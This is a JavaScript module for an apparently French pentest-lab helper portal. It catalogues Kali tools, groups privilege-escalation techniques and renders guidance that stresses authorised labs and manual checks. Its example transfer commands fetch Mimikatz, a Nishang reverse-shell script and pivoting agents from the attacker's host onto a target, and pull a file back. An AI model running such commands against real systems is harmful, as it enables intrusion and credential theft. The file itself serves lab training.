 'use strict';
/* DESK Avatar v2 · guide local déterministe. Aucune detection ni execution externe. */
(function(root){
 const esc=s=>String(s??'').replace(/[&<>"']/g,c=>({'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;',"'":'&#39;'}[c]));
 const ROOT='/home/kali/Desktop/script';
 const tools=[
  ['linpeas','LinPEAS','linux/enumeration/linpeas.sh',true,'Linux cible'],
  ['pspy64','pspy64','linux/enumeration/pspy64',true,'Linux cible'],
  ['pspy32','pspy32','linux/enumeration/pspy32',true,'Linux cible'],
  ['chisel_linux','Chisel Linux','linux/pivot/chisel_1.13.0_linux_amd64',true,'Linux cible'],
  ['ligolo_agent_linux','Ligolo Linux agent','linux/pivot/ligolo-ng_agent_0.9.2_linux_amd64',true,'Linux cible'],
  ['ligolo_proxy_linux','Ligolo Linux proxy','linux/pivot/ligolo-ng_proxy_0.9.2_linux_amd64',true,'Kali'],
  ['adrecon','ADRecon','ADRecon/ADRecon.ps1',true,'PowerShell'],
  ['nishang_module','Nishang','nishang/nishang.psm1',true,'PowerShell'],
  ['juicypotato','JuicyPotato','JuicyPotato.exe',true,'Windows cible'],
  ['winpeas','WinPEAS x64','windows/enumeration/winPEASx64.exe',false,'Windows cible'],
  ['mimikatz','Mimikatz x64','windows/credentials/mimikatz/x64/mimikatz.exe',false,'Windows cible'],
  ['powerup','PowerUp.ps1','PowerSploit/Privesc/PowerUp.ps1',false,'PowerShell'],
  ['nishang_tcp','Nishang TCP','nishang/Shells/Invoke-PowerShellTcp.ps1',false,'PowerShell'],
  ['chisel_windows','Chisel Windows','windows/pivot/chisel_windows_amd64.exe',false,'Windows cible'],
  ['ligolo_windows','Ligolo Windows','windows/pivot/ligolo-agent_windows_amd64.exe',false,'Windows cible']
 ];
 const toolMap=Object.fromEntries(tools.map(([id,name,relative,verified,env])=>[id,{id,name,relative,verified,env}]));
 function pathRoot(cfg){const v=String(cfg?.toolroot||ROOT);return /^[\w./-]+$/.test(v)&&v.startsWith('/')?v.replace(/\/$/,''):ROOT;}
 function resolvePaths(text,cfg){
  let s=String(text||'');const base=pathRoot(cfg);
  s=s.replace(/\{\{\s*tool\.([\w-]+)\s*\}\}/gi,(m,k)=>toolMap[k.toLowerCase()]?base+'/'+toolMap[k.toLowerCase()].relative:m);
  // Les racines historiques connues sont remappees, jamais les fichiers inconnus.
  s=s.replace(/(?:\/home\/kali|~|\$HOME)\/Desktop\/script(?=\/|\b)/g,base);
  s=s.replaceAll(base+'/windows/powershell/powersploit/',base+'/PowerSploit/');
  s=s.replaceAll(base+'/windows/powershell/nishang/',base+'/nishang/');
  return s;
 }
 function pathHits(text,cfg){const s=String(text||'');const base=pathRoot(cfg);const hits=[];
  for(const t of Object.values(toolMap))if(s.toLowerCase().includes(t.relative.toLowerCase())||new RegExp('\\{\\{\\s*tool\\.'+t.id+'\\s*\\}\\}','i').test(s)||s.toLowerCase().includes(t.name.toLowerCase()))hits.push(t);
  return hits;
 }
 function platform(e){
  if(e.category==='Privilege Escalation'){
   const n=/^d07:pre(\d+)$/.exec(e.id||'');if(n)return Number(n[1])<=42?'Windows':'Linux';
  }
  if(e.category==='Active Directory')return 'AD';
  if(e.category==='Web')return 'Web';
  if(e.category==='Windows')return 'Windows';if(e.category==='Linux')return 'Linux';
  const t=[e.title,e.subcategory,e.section].join(' ');
  if(/winpeas|powershell|windows|registry|sebackup|winrm/i.test(t))return 'Windows';
  if(/linux|linpeas|sudo|suid|cron|docker|nfs/i.test(t))return 'Linux';
  return 'Mixte';
 }
 const GROUPS={
  Windows:[['00-context','00 · Contexte / Enumération',/contexte|winpeas|privesccheck|powerup/i],['10-tokens','10 · Tokens et privilèges',/seimpersonate|sebackup|serestore|setakeownership|sedebug|seload|setcb/i],['20-services','20 · Services, binaires et DLL',/service|dll|unquoted|iis|acl faible/i],['30-jobs','30 · Tâches et registre',/scheduled|autorun|alwaysinstallelevated|registre/i],['40-credentials','40 · Identifiants, sessions et fichiers',/credential|autologon|unattend|history|dpapi|profils|session/i],['50-policy','50 · Politiques et correctifs',/uac|applocker|defender|groupe|correctif|lolbin/i]],
  Linux:[['00-context','00 · Contexte / Enumération',/contexte|linpeas|lse|pspy/i],['10-sudo','10 · Sudo, SUID et capabilities',/sudo|suid|capabilit|doas|env_keep|gtfobin/i],['20-jobs','20 · Jobs, services et bibliothèques',/cron|systemd|timer|path hijack|libraries|wildcard|processus/i],['30-files','30 · Fichiers, ACL et secrets',/passwd|shadow|ssh|acl|history|backup|socket|configuration/i],['40-container','40 · Conteneurs et montages',/docker|lxd|lxc|conteneur|nfs|mount|fstab|disk|shadow/i],['50-policy','50 · Kernel, politiques et preuves',/kernel|polkit|apparmor|selinux|seccomp|preuve|root/i]]
 };
 function group(e){if(e.category!=='Privilege Escalation')return e.subcategory||e.section||'Sans sous-section';
  const p=platform(e),title=e.title||'';
  const rules=GROUPS[p]||[];for(const [,label,regex] of rules)if(regex.test(title))return p+' · '+label;
  return p+' · '+(e.section||'Autres vérifications');
 }
 function family(e){const x=[e.title,e.subcategory,e.section,e.code?.slice(0,220)].join(' ').toLowerCase();
  const families=[
  ['nmap',/\bnmap\b|scan.*ports?|ports.*scan/],['winpeas',/winpeas|privesccheck|powerup/],['linpeas',/linpeas|pspy|lse\b/],['smb',/smbclient|netexec|\bsmb\b|445\b/],['ldap',/ldap|rootdse|windapsearch/],['kerberos',/kerberos|kerberoast|as.rep|spn/],['bloodhound',/bloodhound|genericall|writedacl|writeowner/],['service',/service|scheduled task|unquoted|dll search/],['sudo',/\bsudo\b|suid|sgid|capabilit/],['web',/http|https|curl|ffuf|wordpress|sqli|ssti|ssrf|idor/],['pivot',/ligolo|chisel|socks|proxychains|tunnel|port forwarding/],['transfer',/scp|download|upload|iwr|invoke-webrequest|http.server/],['credentials',/credential|password|hash|mimikatz|secretsdump/],['report',/rapport|report|preuve|proof|capture|notes/]
  ];for(const [name,re] of families)if(re.test(x))return name;return 'general';}
 const EXPLAIN={
  nmap:['Cible et plage autorisée connus; identifier l’exposition réseau.','Adresse IP, ports et type de scan définis; Nmap disponible.','Les lignes open/service/version constituent des observations; corréler avec un contrôle ciblé.','Vérifier les services exposés et leur authentification; consigner la sortie.','En cas de résultat vide : vérifier routage, résolution et politique de filtrage.'],
  winpeas:['Après obtention manuelle d’un accès Windows peu privilégié; inventorier le contexte.','Session Windows, architecture et droits confirmés; copie de l’outil préparée.','Un indicateur PEAS ne prouve pas une vulnérabilité : examiner ACL, propriétaire et contexte.','Vérifier manuellement les privilèges, services, tâches et permissions signalés.','Si l’outil ne tourne pas, employer commandes natives Windows adaptées au shell.'],
  linpeas:['Après accès Linux; contextualiser permissions et processus.','Shell Linux, droits, architecture et chemins de transfert vérifiés.','Les couleurs et alertes sont des indices, pas une exploitation confirmée.','Examiner sudo, SUID, services, cron et fichiers pertinents.','En cas de dépendance absente, utiliser les vérifications natives sans modifier la cible.'],
  smb:['Service SMB détecté et test autorisé.','Port accessible et type d’authentification permis clairement déterminés.','Distinguer refus, session anonyme et partage effectivement lisible/modifiable.','Consigner les partages et droits; sélectionner la fiche d’authentification appropriée.','Comparer l’accès avec authentification autorisée et vérifier DNS/connectivité.'],
  ldap:['LDAP/AD exposé dans le périmètre autorisé.','FQDN DC, contexte LDAP, IP et méthode de bind connus.','Ne pas confondre lecture anonyme et données accessibles après authentification.','Documenter domain/forest, comptes et permissions observées.','Corriger DNS, bind ou contexte de base avant de répéter une requête.'],
  kerberos:['Services Kerberos et domaine identifiés.','DC/KDC, realm, DNS, heure et autorisations confirmés.','Une réponse Kerberos ne démontre pas à elle seule un accès privilégié.','Consigner les comptes, SPN et droits sans inférer la réussite d’une technique.','Vérifier realm/FQDN, synchronisation horaire et identifiants.'],
  bloodhound:['Des relations AD ont été observées dans un lab autorisé.','Objets source/cible, collecteur adapté et permissions vérifiées.','Une arête représente un droit ou une relation, non la réussite d’une attaque.','Examiner les prérequis et le risque de modification avant toute action manuelle.','Comparer avec LDAP/ACL natives et vérifier les droits effectivement présents.'],
  service:['Étudier une configuration de service, DLL ou tâche identifiée.','Droits de service/fichier, propriétaire et contexte utilisateur confirmés.','Une permission dangereuse est un indice; vérifier quel objet est réellement modifiable.','Noter la configuration effective puis vérifier les conditions d’une élévation.','Vérifier les ACL effectives et distinguer chemins, binaires et services.'],
  sudo:['Vérifier les possibilités de privilèges Linux.','Utilisateur, groupes, sudoers, binaire et permissions connus.','Différencier droit d’exécuter et exécution réellement élevée.','Vérifier les règles sudo et propriétaires avant tout essai manuel.','Examiner SUID, capabilities et tâches planifiées selon les constats.'],
  web:['Application web accessible dans le périmètre du lab.','URL, hôte virtuel, méthode HTTP et authentification requis renseignés.','Comparer code HTTP, corps, redirection et différence avec une requête témoin.','Documenter le point d’entrée et déterminer les vérifications manuelles pertinentes.','Vérifier cookies, vhost, paramètres et comportement de référence.'],
  pivot:['Sous-réseau et accès intermédiaire déjà identifiés.','Interfaces, routes, ports, plateformes et outils de tunnel documentés.','Vérifier séparément connectivité, routes et service côté distant.','Préparer le chemin réseau puis l’exécuter manuellement hors du portail si autorisé.','Examiner pare-feu local, sens du tunnel et route de retour.'],
  transfer:['Transfert de fichier nécessaire sur un hôte autorisé.','Emplacement réel du fichier, réseau et shell de destination confirmés.','Une réponse HTTP ou un retour SCP ne valide pas l’exécution ni l’intégrité du fichier.','Comparer taille/empreinte après transfert, puis documenter destination.','Utiliser SCP, IWR ou Evil-WinRM selon le canal disponible.'],
  credentials:['Identifiants déjà obtenus légalement dans le lab.','Périmètre, compte, domaine et service autorisés vérifiés.','Un échec peut signifier compte, service ou politique incorrects; ne pas multiplier les essais.','Relier l’observation à la machine et noter le niveau d’accès confirmé.','Vérifier format UPN/DOMAIN\\user, hash ou mot de passe, et service visé.'],
  report:['Formaliser les observations et preuves du lab.','Cible et contexte de vérification connus.','Séparer preuve directement observée, hypothèse et échec.','Consigner commandes, sorties, captures et limites.','Revenir à la checklist et identifier les preuves manquantes.'],
  general:['Utiliser lorsque les prérequis de la technique sont rencontrés.','Identifier cible, système, droits, outil et paramètres requis avant la copie.','Le résultat dépend de la commande; noter précisément stdout/stderr, sans supposer le succès.','Vérifier l’hypothèse manuellement, documenter puis consulter l’étape suivante.','Contrôler shell, version, chemin, droits et connectivité; consulter la fiche source.']
 };
 function describe(e,overrides={}){const f=family(e),[when,pre,interpret,next,alt]=EXPLAIN[f];
  return {family:f,when:overrides.when||when,goal:overrides.goal||(`Vérifier « ${e.title||'cette technique'} » dans le contexte du lab, sans exécution automatique.`),prereq:overrides.prereq||pre,interpret:overrides.interpret||interpret,next:overrides.next||next,alternatives:overrides.alternatives||alt,source:overrides&&Object.values(overrides).some(Boolean)?'Contextualisation éditée':'Guide documentaire indicatif · à confirmer'};
 }
 function guideHtml(e,stage,overrides={},cfg={}){const m=describe(e,overrides),hits=pathHits(e.code,cfg),root=pathRoot(cfg);
  const fields=[['Quand l’utiliser',m.when],['Objectif',m.goal],['Prérequis',m.prereq],['Interpréter les résultats',m.interpret],['Prochaines vérifications',m.next],['Alternatives si échec',m.alternatives]];
  const signals=[];
  if(/\b(?:\/{0,1}home\/kali|~|\$HOME)\/Desktop\/script|\{\{tool\./i.test(e.code||''))signals.push('Chemins Kali affichés suivant le profil; vérifier les fichiers individuels.');
  if(/\bIP_KALI\b|\bIP_CIBLE\b/i.test(e.code||''))signals.push('Vérifier l’IP et le terminal cible avant copie.');
  return `<div class="av-guide-preview"><b>Contexte :</b> ${esc(m.when)} <b>Prérequis :</b> ${esc(m.prereq)}</div><details class="av-guide-block" data-guide-id="${esc(e.id)}"><summary>Guide technique · ${esc(m.family)} · ${esc(m.source)}</summary><dl>${fields.map(([k,v])=>`<div><dt>${esc(k)}</dt><dd>${esc(v)}</dd></div>`).join('')}</dl>${hits.length?`<p class="av-guide-tools">Chemins du lab Kali (${esc(root)}) : ${hits.map(t=>`<span title="${esc(t.verified?'Contrôlé lors de l’audit Kali du 26/10':'Déclaré ou proposé — fichier non contrôlé')}">${esc(t.name)} · ${t.verified?'Présent lors de l’audit':'À vérifier'}</span>`).join(' · ')}</p>`:''}${signals.map(x=>`<p class="av-guide-caution">${esc(x)}</p>`).join('')}<p class="av-guide-note">Texte explicatif : pas une attestation de syntaxe, de réussite ni de conformité d’une commande.</p></details>`;
 }
 function examples(cfg={}){const base=pathRoot(cfg),ip='{{ip}}',kali='{{kali}}';
  return [
   ['Serveur HTTP local · terminal Kali',`cd ${base} && python3 -m http.server 8000 --bind 0.0.0.0`,'Le service HTTP doit être lancé/arrêté manuellement; ne pas le démarrer depuis le portail.'],
   ['SCP WinPEAS · terminal Kali',`scp ${base}/windows/enumeration/winPEASx64.exe {{user}}@${ip}:'C:/Users/Public/winPEASx64.exe'`,'Nécessite OpenSSH/SSH sur la cible Windows, chemin déclaré non vérifié.'],
   ['SCP PowerUp · terminal Kali',`scp ${base}/PowerSploit/Privesc/PowerUp.ps1 {{user}}@${ip}:'C:/Users/Public/PowerUp.ps1'`,'PowerSploit est lié à /usr/share/windows-resources/powersploit dans le journal Kali; vérifier le fichier.'],
   ['SCP Mimikatz · terminal Kali',`scp ${base}/windows/credentials/mimikatz/x64/mimikatz.exe {{user}}@${ip}:'C:/Users/Public/mimikatz.exe'`,'Chemin déclaré, présence du binaire non contrôlée.'],
   ['IWR WinPEAS · PowerShell cible',`iwr http://${kali}:8000/windows/enumeration/winPEASx64.exe -OutFile C:\\Users\\Public\\winPEASx64.exe`,'Le serveur local Kali doit servir la racine outils; réseau/firewall à vérifier.'],
   ['IWR Nishang · PowerShell cible',`iwr http://${kali}:8000/nishang/Shells/Invoke-PowerShellTcp.ps1 -OutFile C:\\Users\\Public\\Invoke-PowerShellTcp.ps1`,'Le chemin HTTP doit correspondre à la structure réelle, pas à windows/powershell/nishang.'],
   ['IWR PowerUp · PowerShell cible',`iwr http://${kali}:8000/PowerSploit/Privesc/PowerUp.ps1 -OutFile C:\\Users\\Public\\PowerUp.ps1`,'PowerSploit via le lien Kali, vérifier le fichier réel.'],
   ['SCP tout le dossier Windows · terminal Kali',`scp -r ${base}/windows {{user}}@${ip}:'C:/Users/Public/'`,'Nécessite SSH serveur Windows et autorisation d’écriture.'],
   ['IWR Mimikatz · PowerShell cible',`iwr http://${kali}:8000/windows/credentials/mimikatz/x64/mimikatz.exe -OutFile C:\\Users\\Public\\mimikatz.exe`,'Présence du binaire non vérifiée; Windows peut bloquer son téléchargement.'],
   ['IWR Chisel · PowerShell cible',`iwr http://${kali}:8000/windows/pivot/chisel_windows_amd64.exe -OutFile C:\\Users\\Public\\chisel.exe`,'Chemin proposé par le lab, vérifier son existence ou ajuster après audit.'],
   ['IWR Ligolo · PowerShell cible',`iwr http://${kali}:8000/windows/pivot/ligolo-agent_windows_amd64.exe -OutFile C:\\Users\\Public\\ligolo-agent.exe`,'Chemin proposé par le lab, vérifier le nom/version.'],
   ['Evil-WinRM upload Mimikatz · session Evil-WinRM',`upload ${base}/windows/credentials/mimikatz/x64/mimikatz.exe C:\\Users\\Public\\mimikatz.exe`,'Chemin à confirmer et compte cible autorisé.'],
   ['Evil-WinRM upload PowerUp · session Evil-WinRM',`upload ${base}/PowerSploit/Privesc/PowerUp.ps1 C:\\Users\\Public\\PowerUp.ps1`,'PowerSploit existe via lien Kali mais emplacement du script individuel à vérifier.'],
   ['Evil-WinRM upload · session Evil-WinRM',`upload ${base}/windows/enumeration/winPEASx64.exe C:\\Users\\Public\\winPEASx64.exe`,'Commande native à une session Evil-WinRM, pas une commande shell Kali générique.'],
   ['Evil-WinRM download · session Evil-WinRM',`download C:\\Users\\Public\\rapport.txt /home/kali/Desktop/rapport.txt`,'Chemin source et session WinRM à vérifier.']
  ];
 }
 function pathsHtml(cfg={}){const base=pathRoot(cfg);return `<div class="av-path-panel"><div class="av-path-header"><strong>Chemins Kali · ${esc(base)}</strong><small>Hors ligne · 9 chemins observés dans le rapport utilisateur (26/10) ; les autres déclarés seulement</small></div><details><summary>Inventaire des outils (${tools.length})</summary><div class="av-path-list">${tools.map(([id,name,rel,verified,env])=>`<div><code>${esc(base+'/'+rel)}</code><span>${esc(name)} · ${esc(env)} · ${verified?'Présent dans audit Kali':'Non vérifié individuellement'}</span></div>`).join('')}</div></details><details><summary>Transferts manuels SCP · IWR · Evil-WinRM</summary><p>Ces commandes ne sont jamais exécutées par Avatar. Seule la copie manuelle est prévue.</p>${examples(cfg).map(([label,cmd,note],i)=>`<div class="av-transfer-row"><strong>${esc(label)}</strong><pre>${esc(cmd)}</pre><small>${esc(note)}</small><button class="tinybtn" data-path-copy="${i}">Copier (si variables disponibles)</button></div>`).join('')}</details></div>`;}
 const api={tools,toolMap,ROOT,pathRoot,resolvePaths,pathHits,platform,group,family,describe,guideHtml,examples,pathsHtml};
 if(typeof module!=='undefined'&&module.exports)module.exports=api;root.AvatarGuide=api;
})(typeof window!=='undefined'?window:globalThis);
